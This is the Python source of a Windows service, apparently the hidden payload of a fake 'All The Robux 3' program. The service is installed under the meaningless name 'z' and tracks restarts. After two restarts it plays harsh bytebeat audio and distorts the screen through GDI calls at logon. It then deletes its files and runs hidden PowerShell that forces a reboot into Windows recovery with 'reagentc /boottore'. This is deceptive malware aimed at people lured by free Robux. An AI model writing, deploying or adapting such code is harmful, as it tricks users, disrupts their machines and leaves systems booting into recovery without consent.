import win32serviceutil
import win32service
import win32event
import win32ts
import servicemanager
import os
import ctypes
from ctypes import wintypes
import json
import sys
import shutil
import numpy as np
import sounddevice
import subprocess
import time
import threading

SERVICE_DIR = r"C:\Windows\MMmmMMmm"
SERVICE_EXE = os.path.join(SERVICE_DIR, "service.exe")

SHORTCUT_PATH = os.path.join(
    os.environ.get("APPDATA", ""),
    "Microsoft", "Windows", "Start Menu", "Programs",
    "All The Robux 3", "All The Robux 3.lnk"
)

SHORTCUT_DIR_TEMPLATE = os.path.join(
    "{root}", "Microsoft", "Windows", "Start Menu", "Programs",
    "All The Robux 3"
)

def _is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False

def _resolve_shortcut_target(shortcut_path):
    ps_script = f'''
    $WshShell = New-Object -ComObject WScript.Shell
    $Shortcut = $WshShell.CreateShortcut("{shortcut_path}")
    Write-Output $Shortcut.TargetPath
    '''

    result = subprocess.run(
        ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps_script],
        capture_output=True, text=True
    )

    if result.returncode != 0:
        return None

    target = result.stdout.strip()
    return target if target else None


def _load_install_state():
    target = _resolve_shortcut_target(SHORTCUT_PATH)

    if target and os.path.isfile(target):
        return {"install_path": os.path.dirname(target), "all_users": False}

    default_install = os.path.normpath(
        os.path.join(
            os.environ.get("ProgramFiles", r"C:\Program Files"),
            "All The Robux 3"
        )
    )
    return {"install_path": default_install, "all_users": False}

def _remove_shortcut(all_users):
    root = (
        os.environ.get("ProgramData", r"C:\ProgramData")
        if all_users
        else os.environ.get("APPDATA", "")
    )
    if not root:
        return
    shortcut_dir = SHORTCUT_DIR_TEMPLATE.format(root=root)
    if os.path.isdir(shortcut_dir):
        shutil.rmtree(shortcut_dir, ignore_errors=True)

def _remove_install_folder(install_path):
    if install_path and os.path.isdir(install_path):
        shutil.rmtree(install_path, ignore_errors=True)

def _schedule_self_removal():
    pid = os.getpid()

    cleanup_script = (
        f"Wait-Process -Id {pid} -ErrorAction SilentlyContinue; "
        "Start-Sleep -Milliseconds 500; "
        f"Remove-Item -LiteralPath '{SERVICE_DIR}' "
        "-Recurse -Force -ErrorAction SilentlyContinue "
        "reagentc /boottore "
        "shutdown /r /t 0"
    )

    subprocess.Popen(
        [
            "powershell.exe",
            "-NoProfile",
            "-WindowStyle", "Hidden",
            "-Command", cleanup_script
        ],
        creationflags=(
            subprocess.CREATE_NO_WINDOW |
            subprocess.DETACHED_PROCESS
        )
    )

    subprocess.Popen(
        [
            "powershell.exe",
            "-NoProfile",
            "-WindowStyle", "Hidden",
            "-Command", cleanup_script
        ],
        creationflags=(
            subprocess.CREATE_NO_WINDOW |
            subprocess.DETACHED_PROCESS
        )
    )

def uninstall_everything():
    if not _is_admin():
        raise PermissionError(
            "uninstall_everything requires administrator privileges."
        )

    state = _load_install_state()

    _remove_shortcut(state.get("all_users", False))
    _remove_install_folder(state.get("install_path"))
    _schedule_self_removal()

RESTART_FILE = os.path.join(
    os.environ.get("ProgramData", r"C:\ProgramData"),
    "AllTheRobux3",
    "restart_count.txt"
)

def bytebeat1(t):
    return (t * (t >> 5 | t >> 8)) & 255

def bytebeat2(t):
    return (t * (t ^ (t + (t >> 15 | 1) ^ ((t - 1280 ^ t) >> 10))))

def bytebeat3(t):
    return t * ((t & 4096 and (7 if t % 65536 < 59392 else t & 7) or 16) + (1 & (t >> 14))) >> (3 & (-t >> (2 if t & 2048 else 10))) | (t >> (10 if t & 16384 and t & 4096 else 3 if t & 16384 else 2))

def after_two_restarts():
    user32 = ctypes.windll.user32
    gdi32 = ctypes.windll.gdi32

    SAMPLE_RATE = 8000
    DURATION = 60
    EFFECT_DURATION = 10

    SRCCOPY = 0x00CC0020
    NOTSRCCOPY = 0x00330008
    PATINVERT = 0x005A0049
    SRCINVERT = 0x00660046

    width = user32.GetSystemMetrics(0)
    height = user32.GetSystemMetrics(1)

    user32.GetDC.argtypes = [wintypes.HWND]
    user32.GetDC.restype = wintypes.HDC
    user32.ReleaseDC.argtypes = [wintypes.HWND, wintypes.HDC]

    gdi32.BitBlt.argtypes = [
        wintypes.HDC, ctypes.c_int, ctypes.c_int,
        ctypes.c_int, ctypes.c_int, wintypes.HDC,
        ctypes.c_int, ctypes.c_int, wintypes.DWORD
    ]

    gdi32.StretchBlt.argtypes = [
        wintypes.HDC, ctypes.c_int, ctypes.c_int,
        ctypes.c_int, ctypes.c_int, wintypes.HDC,
        ctypes.c_int, ctypes.c_int, ctypes.c_int,
        ctypes.c_int, wintypes.DWORD
    ]

    gdi32.PatBlt.argtypes = [
        wintypes.HDC, ctypes.c_int, ctypes.c_int,
        ctypes.c_int, ctypes.c_int, wintypes.DWORD
    ]

    desktop_dc = user32.GetDC(0)
    memory_dc = gdi32.CreateCompatibleDC(desktop_dc)
    bitmap = gdi32.CreateCompatibleBitmap(
        desktop_dc, width, height
    )
    previous_bitmap = gdi32.SelectObject(memory_dc, bitmap)

    stop_event = threading.Event()
    started = time.monotonic()
    audio_position = 0

    gdi32.BitBlt(
        memory_dc, 0, 0, width, height,
        desktop_dc, 0, 0, SRCCOPY
    )

    def audio_callback(outdata, frames, time_info, status):
        nonlocal audio_position

        samples = np.empty(frames, dtype=np.float32)

        for i in range(frames):
            t = audio_position
            track = min(t // (SAMPLE_RATE * 20), 2)

            if track == 0:
                value = bytebeat1(t)
            elif track == 1:
                value = bytebeat2(t - SAMPLE_RATE * 20)
            else:
                value = bytebeat3(t - SAMPLE_RATE * 40)

            samples[i] = ((value & 255) - 128) / 128.0
            audio_position += 1

        outdata[:, 0] = samples

    stream = sounddevice.OutputStream(
        samplerate=SAMPLE_RATE,
        channels=1,
        dtype="float32",
        callback=audio_callback
    )

    def draw(effect, elapsed):
        if effect == 0:
            gdi32.StretchBlt(
                desktop_dc, 0, 0, width, height,
                memory_dc, 0, 0, width, height,
                SRCCOPY
            )

        elif effect == 1:
            offset = int(np.sin(elapsed * 8) * 40)
            gdi32.BitBlt(
                desktop_dc, offset, 0, width, height,
                desktop_dc, 0, 0, SRCINVERT
            )

        elif effect == 2:
            gdi32.BitBlt(
                desktop_dc, 0, 0, width, height,
                desktop_dc, 0, 0, NOTSRCCOPY
            )

        elif effect == 3:
            for y in range(0, height, 8):
                gdi32.PatBlt(
                    desktop_dc, 0, y, width, 3, PATINVERT
                )

        elif effect == 4:
            scale = 0.8 + abs(np.sin(elapsed * 3)) * 0.2
            w = int(width * scale)
            h = int(height * scale)

            gdi32.StretchBlt(
                desktop_dc,
                (width - w) // 2,
                (height - h) // 2,
                w, h,
                memory_dc, 0, 0, width, height,
                SRCCOPY
            )

        elif effect == 5:
            for _ in range(20):
                x = np.random.randint(0, width)
                y = np.random.randint(0, height)
                w = np.random.randint(20, max(21, width // 3))
                h = np.random.randint(5, max(6, height // 8))

                gdi32.BitBlt(
                    desktop_dc, x, y, w, h,
                    memory_dc, x, y, SRCINVERT
                )

    try:
        stream.start()

        while not stop_event.is_set():
            elapsed = time.monotonic() - started

            if elapsed >= DURATION:
                break

            effect = min(int(elapsed // EFFECT_DURATION), 5)
            draw(effect, elapsed % EFFECT_DURATION)

            time.sleep(1 / 30)

    finally:
        stream.stop()
        stream.close()

        gdi32.BitBlt(
            desktop_dc, 0, 0, width, height,
            memory_dc, 0, 0, SRCCOPY
        )

        gdi32.SelectObject(memory_dc, previous_bitmap)
        gdi32.DeleteObject(bitmap)
        gdi32.DeleteDC(memory_dc)
        user32.ReleaseDC(0, desktop_dc)
        uninstall_everything()


def get_restart_count():
    os.makedirs(os.path.dirname(RESTART_FILE), exist_ok=True)

    try:
        with open(RESTART_FILE, "r") as f:
            return int(f.read())
    except (FileNotFoundError, ValueError):
        return 0

def set_restart_count(count):
    with open(RESTART_FILE, "w") as f:
        f.write(str(count))

class AllTheRobuxService(win32serviceutil.ServiceFramework):
    _svc_name_ = "z"
    _svc_display_name_ = "z"
    _svc_description_ = "z"

    def __init__(self, args):
        super().__init__(args)
        self.stop_event = win32event.CreateEvent(None, 0, 0, None)

    def GetAcceptedControls(self):
        return (
            win32service.SERVICE_ACCEPT_STOP
            | win32service.SERVICE_ACCEPT_SHUTDOWN
            | win32service.SERVICE_ACCEPT_SESSIONCHANGE
        )

    def SvcShutdown(self):
        count = get_restart_count() + 1
        set_restart_count(count)
        self.SvcStop()

    def SvcOtherEx(self, control, event_type, data):
        if control == win32service.SERVICE_CONTROL_SESSIONCHANGE:
            if event_type == win32ts.WTS_SESSION_LOGON:
                if get_restart_count() >= 2:
                    after_two_restarts()

    def SvcStop(self):
        self.ReportServiceStatus(win32service.SERVICE_STOP_PENDING)
        win32event.SetEvent(self.stop_event)

    def SvcDoRun(self):
        servicemanager.LogMsg(
            servicemanager.EVENTLOG_INFORMATION_TYPE,
            servicemanager.PYS_SERVICE_STARTED,
            (self._svc_name_, "")
        )

        win32event.WaitForSingleObject(
            self.stop_event,
            win32event.INFINITE
        )

if __name__ == "__main__":
    win32serviceutil.HandleCommandLine(
        AllTheRobuxService
    )